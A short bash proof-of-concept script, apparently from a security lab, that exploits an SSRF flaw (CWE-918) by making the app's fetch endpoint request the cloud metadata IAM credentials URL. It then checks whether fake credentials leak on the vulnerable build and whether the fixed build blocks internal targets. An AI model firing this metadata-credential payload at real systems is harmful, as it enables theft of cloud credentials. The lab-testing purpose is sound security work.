#!/usr/bin/env bash
# V03 - SSRF (CWE-918). Alcanza el IMDS falso en 169.254.169.254.
POC_ID=V03; source "$(dirname "$0")/lib.sh"
URL="http://169.254.169.254/latest/meta-data/iam/security-credentials/fake-lab-role"
RESP="$(curl -s --get "$BASE/api/fetch" --data-urlencode "url=$URL")"
record "GET /api/fetch?url=<IMDS>" "$RESP"
# Flujo legitimo: un destino PUBLICO (8.8.8.8). El lab no tiene egress, asi que
# la peticion no completa; lo que se comprueba es que la POLITICA lo permite
# (no lo marca como "interno bloqueado"), a diferencia del destino interno.
LEGIT="$(curl -s -m 8 --get "$BASE/api/fetch" --data-urlencode "url=http://8.8.8.8")"
record "GET /api/fetch?url=http://8.8.8.8 (destino publico, flujo legitimo)" "$LEGIT"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && pass "credenciales (falsas) del IMDS robadas via SSRF" || fail "no se alcanzo el metadata"
else
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && fail "el SSRF aun alcanza el metadata"
  echo "$RESP"  | grep -q "interno bloqueado" || fail "no se bloqueo el destino interno"
  echo "$LEGIT" | grep -q "interno bloqueado" && fail "la politica bloquea tambien destinos publicos (demasiado estricta)"
  pass "destino interno bloqueado y destino publico permitido por la politica (sin egress en el lab)"
fi
